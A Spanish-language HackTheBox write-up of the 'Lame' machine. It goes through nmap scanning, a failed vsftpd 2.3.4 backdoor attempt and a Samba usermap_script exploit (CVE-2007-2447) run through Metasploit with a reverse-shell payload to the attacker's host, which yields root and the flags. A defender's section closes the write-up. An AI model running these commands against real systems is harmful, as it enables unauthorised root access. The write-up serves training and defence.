# Lame — HackTheBox

<img src="../../../img/writeups/hackthebox-facil-lame.svg" width="100%" alt="Lame">

**Dificultad:** Fácil | **SO:** Linux (Debian, según huella `smb-os-discovery`: Samba 3.0.20-Debian) | **Fecha:** 27/12/2026 | **Autor:** krinoxx | **Plataforma:** [Lame (HackTheBox)](https://app.hackthebox.com/machines/Lame)

Máquina fácil y clásica de HackTheBox que no expone ningún servicio web: toda la superficie de ataque está en FTP, SSH, Samba (SMB) y `distccd`. El vector de entrada real es una vulnerabilidad de inyección de comandos en la opción `username map script` de Samba (conocida como **CVE-2007-2447**), explotable de forma remota y no autenticada a través del módulo de Metasploit `exploit/multi/samba/usermap_script`. Al ejecutarse el proceso Samba vulnerable como root, la explotación entrega una shell de root directamente, sin necesidad de ninguna fase adicional de escalada de privilegios.

## Índice
- [Reconocimiento](#reconocimiento)
- [Enumeración de servicios](#enumeración-de-servicios)
- [Acceso inicial](#acceso-inicial)
- [Escalada de privilegios](#escalada-de-privilegios)
- [Lecciones aprendidas](#lecciones-aprendidas)
  - [Desde el punto de vista del atacante](#desde-el-punto-de-vista-del-atacante)
  - [Desde el punto de vista del defensor](#desde-el-punto-de-vista-del-defensor)

---

## Reconocimiento

Se lanza un escaneo rápido de todos los puertos TCP con Nmap, con descubrimiento de host desactivado (`-Pn`), sin resolución de DNS y a ritmo alto (`--min-rate 5000`), guardando la salida en formato "grepable" (`-oG allPorts`).

#### Captura 01 — nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn contra todos los puertos TCP

<img src="capturas/01-nmap-allports.png" width="100%">

```
nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.129.8.16 -oG allPorts
```

Aparecen abiertos los puertos 21 (FTP), 22 (SSH), 139 y 445 (NetBIOS-SSN / Microsoft-DS, es decir, Samba) y 3632 (`distccd`). Con esa lista ya localizada se lanza un escaneo de versiones y scripts por defecto (`-sCV`) dirigido solo a esos cinco puertos.

#### Captura 02 — nmap -sCV dirigido a los puertos 21, 22, 139, 445 y 3632

<img src="capturas/02-nmap-scv.png" width="100%">

```
nmap -sCV -p21,22,139,445,3632 10.129.8.16 -oN targeted
```

El resultado confirma: **vsftpd 2.3.4** en el FTP (con login anónimo permitido), **OpenSSH 4.7p1 Debian 8ubuntu1**, **Samba smbd 3.X - 4.X** en el 139 y **Samba smbd 3.0.20-Debian** en el 445, y **distccd v1** en el 3632. Los scripts por defecto de Nmap añaden que la firma de mensajes SMB está deshabilitada (`message-signing: disabled (dangerous, but default)`) y que el sistema operativo detectado es Unix/Samba 3.0.20-Debian.

## Enumeración de servicios

No hay servicio web que enumerar en esta máquina, así que el siguiente paso es comprobar si la versión concreta de vsftpd expuesta (2.3.4) tiene algún exploit público conocido, dado que esa versión es famosa por llevar un backdoor en algunas distribuciones de su código fuente.

#### Captura 03 — searchsploit buscando exploits de vsftpd 2.3.4

<img src="capturas/03-searchsploit-vsftpd.png" width="100%">

```
searchsploit vsftpd 2.3.4
```

Aparecen dos resultados para **"vsftpd 2.3.4 - Backdoor Command Execution"** (uno en Python y otro como módulo de Metasploit), así que se prueba primero esta vía antes de mirar Samba.

## Acceso inicial

Se arranca Metasploit y se carga el exploit del backdoor de vsftpd 2.3.4 contra el objetivo.

#### Captura 04 — msfconsole -q arrancando Metasploit

<img src="capturas/04-msfconsole-inicio.png" width="100%">

```
msfconsole -q
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS 10.129.8.16
```

#### Captura 05 — exploit/unix/ftp/vsftpd_234_backdoor con RHOSTS configurado

<img src="capturas/05-vsftpd-backdoor-rhosts.png" width="100%">

Al lanzar `run` sin más configuración, Metasploit avisa de que falta el `LHOST` para el payload.

#### Captura 06 — run falla con OptionValidateError por falta de LHOST

<img src="capturas/06-vsftpd-backdoor-error-lhost.png" width="100%">

```
run
```

Se configura `LHOST` con la IP de la VPN y se vuelve a ejecutar.

#### Captura 07 — set LHOST 10.10.15.114

<img src="capturas/07-vsftpd-backdoor-set-lhost.png" width="100%">

```
set LHOST 10.10.15.114
run
```

#### Captura 08 — El exploit detecta el banner vulnerable pero no logra conectar al backdoor (puerto 6200) y termina sin sesión

<img src="capturas/08-vsftpd-backdoor-fallo.png" width="100%">

El módulo detecta correctamente el banner vulnerable ("vsftpd 2.3.4 banner detected; backdoor may be present") pero no consigue conectar al puerto 6200/TCP donde debería abrirse la shell del backdoor, y el exploit termina sin crear sesión. Se descarta esta vía y se pasa a explotar Samba, dado que la versión detectada (3.0.20-Debian) es vulnerable a la inyección de comandos en `username map script` (CVE-2007-2447).

```
search usermap_script
use exploit/multi/samba/usermap_script
```

#### Captura 09 — Búsqueda y carga del módulo exploit/multi/samba/usermap_script

<img src="capturas/09-usermap-script-search.png" width="100%">

Se configura el objetivo, el payload de shell reversa para Unix y el `LHOST`, y se lanza el exploit.

```
set RHOSTS 10.129.8.16
set payload cmd/unix/reverse
set LHOST 10.10.15.114
run
```

#### Captura 10 — Ejecución de usermap_script: handshake del payload y apertura de sesión

<img src="capturas/10-usermap-script-run.png" width="100%">

El exploit abre la sesión de comandos correctamente.

#### Captura 11 — whoami dentro de la shell obtenida devuelve root directamente

<img src="capturas/11-shell-root-whoami.png" width="100%">

```
whoami
```

El resultado es `root`: la explotación de Samba entrega una shell con privilegios de superusuario desde el primer momento, porque el proceso `smbd` vulnerable se ejecuta como root. Se estabiliza la shell con `script` para poder trabajar más cómodamente.

```
script /dev/null -c bash
```

## Escalada de privilegios

En esta máquina no hace falta ninguna fase de escalada de privilegios independiente: la vulnerabilidad de Samba (CVE-2007-2447) se ejecuta en el contexto del propio proceso `smbd`, que corre como root, de modo que el acceso inicial **ya es** acceso de root. Con la shell obtenida se lee directamente la flag de root.

#### Captura 12 — cat /root/root.txt con la shell de root obtenida por usermap_script

<img src="capturas/12-root-flag.png" width="100%">

```
cat /root/root.txt
```

Para completar también la flag de usuario, se repite el mismo exploit en una segunda sesión y, ya con la shell de root, se lee el fichero de la flag de usuario en el directorio personal de `makis`.

#### Captura 13 — Segunda ejecución de usermap_script abriendo una nueva sesión de comandos

<img src="capturas/13-usermap-script-sesion2.png" width="100%">

#### Captura 14 — cat /home/makis/user.txt leído desde la shell de root

<img src="capturas/14-user-flag.png" width="100%">

```
cat /home/makis/user.txt
```

## Lecciones aprendidas

### Desde el punto de vista del atacante

- Cuando un escaneo de versiones detecta un servicio con un banner de versión "famoso" por llevar un backdoor (como vsftpd 2.3.4), conviene probar ese vector primero, pero sin descartar las demás versiones expuestas si falla: aquí el backdoor del FTP no llegó a abrir el puerto 6200, probablemente porque la imagen de la máquina no incluye el binario troyanizado real, solo el banner.
- Una versión de Samba antigua (3.0.20) con la opción `username map script` habilitada es, por sí sola, un vector de ejecución remota de comandos no autenticada (CVE-2007-2447); merece la pena comprobarla cuando el 139/445 muestran versiones de Samba anteriores a 2007-2010.
- Cuando el exploit se ejecuta en el contexto de un servicio que corre como root (como suele pasar con `smbd`), el acceso inicial puede ser directamente acceso total, sin necesidad de buscar ninguna vía de escalada adicional.

### Desde el punto de vista del defensor

- Actualizar Samba a una versión sin la vulnerabilidad de `username map script`, o directamente deshabilitar esa opción si no es estrictamente necesaria, elimina este vector por completo.
- No ejecutar servicios de red expuestos (como `smbd`) con privilegios de root cuando no es imprescindible; si un servicio compromete al atacante, el impacto debe limitarse al usuario con el que corre ese servicio, no a todo el sistema.
- Deshabilitar el login FTP anónimo y revisar periódicamente qué versiones de los servicios expuestos (vsftpd, Samba, OpenSSH, distccd) siguen activas, dado que varias de ellas en esta máquina (vsftpd 2.3.4, Samba 3.0.20, distccd) llevan años con vulnerabilidades públicas conocidas.
- Habilitar la firma de mensajes SMB (`message signing`), que Nmap marca aquí como deshabilitada por defecto, para mitigar ataques de relay y manipulación de tráfico SMB.

---

*Writeup educativo en entorno controlado.*
